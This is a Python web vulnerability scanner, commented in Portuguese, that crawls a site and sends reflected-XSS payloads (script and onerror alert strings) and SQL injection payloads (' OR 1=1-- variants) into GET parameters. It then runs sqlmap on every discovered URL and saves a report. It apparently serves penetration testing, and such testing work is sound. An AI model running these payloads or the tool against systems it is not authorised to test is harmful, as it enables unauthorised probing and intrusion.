import sys
import subprocess
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, urlencode
from datetime import datetime


# =========================
# Configurações
# =========================

TIMEOUT = 5

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "<img src=x onerror=alert(1)>"
]

SQLI_PAYLOADS = [
    "'",
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR '1'='1'--",
    "' OR 1=1#"
]


# =========================
# Funções auxiliares
# =========================

def is_valid_url(url):
    parsed = urlparse(url)
    return parsed.scheme in ("http", "https")


def is_same_domain(base_url, target_url):
    return urlparse(base_url).netloc == urlparse(target_url).netloc


# =========================
# Crawler simples (GET)
# =========================

def crawl(start_url):
    to_visit = [start_url]
    visited = set()
    urls = []

    while to_visit:
        current_url = to_visit.pop(0)

        if current_url in visited:
            continue

        visited.add(current_url)

        try:
            response = requests.get(current_url, timeout=TIMEOUT)
        except requests.RequestException:
            continue

        urls.append(current_url)

        soup = BeautifulSoup(response.text, "html.parser")

        for link in soup.find_all("a"):
            href = link.get("href")

            if not href:
                continue

            full_url = urljoin(current_url, href)

            if not is_valid_url(full_url):
                continue

            if not is_same_domain(start_url, full_url):
                continue

            if full_url not in visited and full_url not in to_visit:
                to_visit.append(full_url)

    return urls


# =========================
# Extração de parâmetros GET
# =========================

def extract_get_parameters(url):
    parsed = urlparse(url)
    params = {}

    if parsed.query:
        for pair in parsed.query.split("&"):
            if "=" in pair:
                key, _ = pair.split("=", 1)
                params[key] = "1"

    return params


# =========================
# Scanner de XSS Refletido
# =========================

def scan_xss(url, results):
    params = extract_get_parameters(url)

    if not params:
        return

    for param in params:
        for payload in XSS_PAYLOADS:
            test_params = params.copy()
            test_params[param] = payload

            query = urlencode(test_params)
            test_url = f"{url.split('?')[0]}?{query}"

            try:
                response = requests.get(test_url, timeout=TIMEOUT)
            except requests.RequestException:
                continue

            if payload in response.text:
                finding = {
                    "url": test_url,
                    "parameter": param,
                    "payload": payload,
                    "type": "XSS"
                }
                results["xss"].append(finding)
                print("[+] POSSÍVEL XSS REFLETIDO")
                print(f"    URL: {test_url}")
                print(f"    Parâmetro: {param}")
                print(f"    Payload: {payload}")
                print("-" * 60)


# =========================
# Scanner de SQL Injection
# =========================

def scan_sqli(url, results):
    params = extract_get_parameters(url)

    if not params:
        return

    base_query = urlencode(params)
    base_url = f"{url.split('?')[0]}?{base_query}"

    try:
        base_response = requests.get(base_url, timeout=TIMEOUT)
        base_len = len(base_response.text)
    except requests.RequestException:
        return

    for param in params:
        for payload in SQLI_PAYLOADS:
            test_params = params.copy()
            test_params[param] = payload

            query = urlencode(test_params)
            test_url = f"{url.split('?')[0]}?{query}"

            try:
                response = requests.get(test_url, timeout=TIMEOUT)
            except requests.RequestException:
                continue

            diff = abs(len(response.text) - base_len)

            if diff > 50:
                finding = {
                    "url": test_url,
                    "parameter": param,
                    "payload": payload,
                    "diff": diff,
                    "type": "SQLI"
                }
                results["sqli"].append(finding)
                print("[+] POSSÍVEL SQL INJECTION")
                print(f"    URL: {test_url}")
                print(f"    Parâmetro: {param}")
                print(f"    Payload: {payload}")
                print(f"    Diferença de resposta: {diff}")
                print("-" * 60)


def run_sqlmap(url, results):
    print(f"[*] Executando sqlmap na URL {url}")
    print("-" * 60)

    try:
        cmd = [
            "sqlmap",
            "-u", url,
            "--batch",
            "--level=1",
            "--risk=1",
            "--timeout=5",
            "--threads=3"
        ]

        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True
        )

        stdout, stderr = process.communicate(timeout=120)

        if process.returncode == 0:
            output_lines = stdout.strip().split('\n')
            for line in output_lines:
                if "Payload:" in line or "Parameter:" in line or " Injection" in line:
                    print(line.strip())

            results["sqlmap_output"] = stdout
        else:
            print("[!] O sqlmap não encontrou nada ou alguma coisa deu errad..")
            results["sqlmap_output"] = stdout + stderr

    except subprocess.TimeoutExpired:
        print("[!] O sqlmap demorou demais! Vou encerrá-lo pra poupar seu tempo. Não deixe de fazer os testes manuais.")
        subprocess.run(["pkill", "-f", "sqlmap"])
    except FileNotFoundError:
        print("[!] Parecxe que o sqlmap não está instalado.")
    except Exception as e:
        print(f"[!] Ocorreu o seguinte erro  ao invocar o sqlmap: {e}")

    print("-" * 60)



def generate_report(target_url, urls, results):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    report = []
    report.append("=" * 60)
    report.append("RELATÓRIO DE SCANNER DE VULNERABILIDADES (Sqli + XSS)")
    report.append("=" * 60)
    report.append("")
    report.append(f"Data: {timestamp}")
    report.append(f"URL Alvo: {target_url}")
    report.append("")
    report.append("-" * 60)
    report.append("ENDPOINTS ENCONTRADOS")
    report.append("-" * 60)
    report.append("")
    report.append(f"Total de URLs encontradas: {len(urls)}")
    for url in urls:
        report.append(f"  - {url}")
    report.append("")
    report.append("-" * 60)
    report.append("RESULTADOS")
    report.append("-" * 60)
    report.append("")

    if results["xss"]:
        report.append(f"[XSS] Possíveis vulnerabilidades encontradas: {len(results['xss'])}")
        for i, finding in enumerate(results["xss"], 1):
            report.append(f"  {i}. URL: {finding['url']}")
            report.append(f"Parâmetro: {finding['parameter']}")
            report.append(f"Payload: {finding['payload']}")
            report.append("")
    else:
        report.append("[XSS] 'Aparentemtemnte' n~ao foi encontrada nenhuma vulnerabilidade desse tipo")

    report.append("")

    if results["sqli"]:
        report.append(f"[SQL Injection] Possíveis vulnerabilidades encontradas: {len(results['sqli'])}")
        for i, finding in enumerate(results["sqli"], 1):
            report.append(f"  {i}. URL: {finding['url']}")
            report.append(f"Parâmetro: {finding['parameter']}")
            report.append(f"Payload: {finding['payload']}")
            report.append(f"Diferença de resposta: {finding['diff']}")
            report.append("")
    else:
        report.append("[SQL Injection] 'Aparentemente' Não foi encontrada nenhuma vulnerabilidade desse tipo")

    report.append("")
    report.append("-" * 60)
    report.append("CONCLUSÃO")
    report.append("-" * 60)
    report.append("")
    total_vulns = len(results["xss"]) + len(results["sqli"])
    report.append(f"Total de 'possíveis' vulnerabilidades encontradas: {total_vulns}")
    report.append("ATENÇÃO: essa ferramenta, assim como as outras ferramentas de automação, está suscetível a falsos positivos. Não confieu cegamente no que foi gerado. Faça suas próprias verificações")
    report.append("Não seja apenas mais um rodador de script :)")
    report.append("")

    report_text = "\n".join(report)

    print("\n" + report_text)

    filename = "relatorio_scan.txt"
    with open(filename, "w") as f:
        f.write(report_text)

    print(f"\n[*] O relatório foi salvo em: {filename}")


# =========================
# Execução principal
# =========================

def main():
    if len(sys.argv) != 2:
        print("Argumentos inválidos, tente novamente. Printando forma de uso...")
        print("python scanner.py <URL>")
        print("Ex: python scanner.py http://testphp.vulnweb.com")
        sys.exit(1)

    target_url = sys.argv[1]

    results = {
        "xss": [],
        "sqli": [],
        "sqlmap_output": ""
    }

    print("[*] Iniciando os testes")
    print("=" * 60)
    print(f"URL Alvo: {target_url}")
    print("=" * 60)
    print()

    print("[*] Percorrendo os links na página...")
    urls = crawl(target_url)

    print(f"[*] Total de URLs encontradas: {len(urls)}")
    print()

    print("[*] Iniciando a busca por XSS...")
    print("-" * 60)

    for url in urls:
        scan_xss(url, results)

    print()
    print("[*] Iniciando a busca por SQL Injection...")
    print("-" * 60)

    for url in urls:
        scan_sqli(url, results)

    print()
    print("[*] Coleta inicial finalizada, agora iniciando testes com sqlmap...")
    print("-" * 60)

    for url in urls:
        run_sqlmap(url, results)

    print()
    print("=" * 60)
    print("[*] Juntando tudo...")
    print("=" * 60)
    print()

    generate_report(target_url, urls, results)

    print()
    print("[*] Scan finalizado")
    print("ATENÇÃO: essa ferramenta, assim como as outras ferramentas de automação, está suscetível a falsos positivos. Não confieu cegamente no que foi gerado. Faça suas próprias verificações")
    print("Não seja apenas mais um rodador de script :)")


if __name__ == "__main__":
    main()
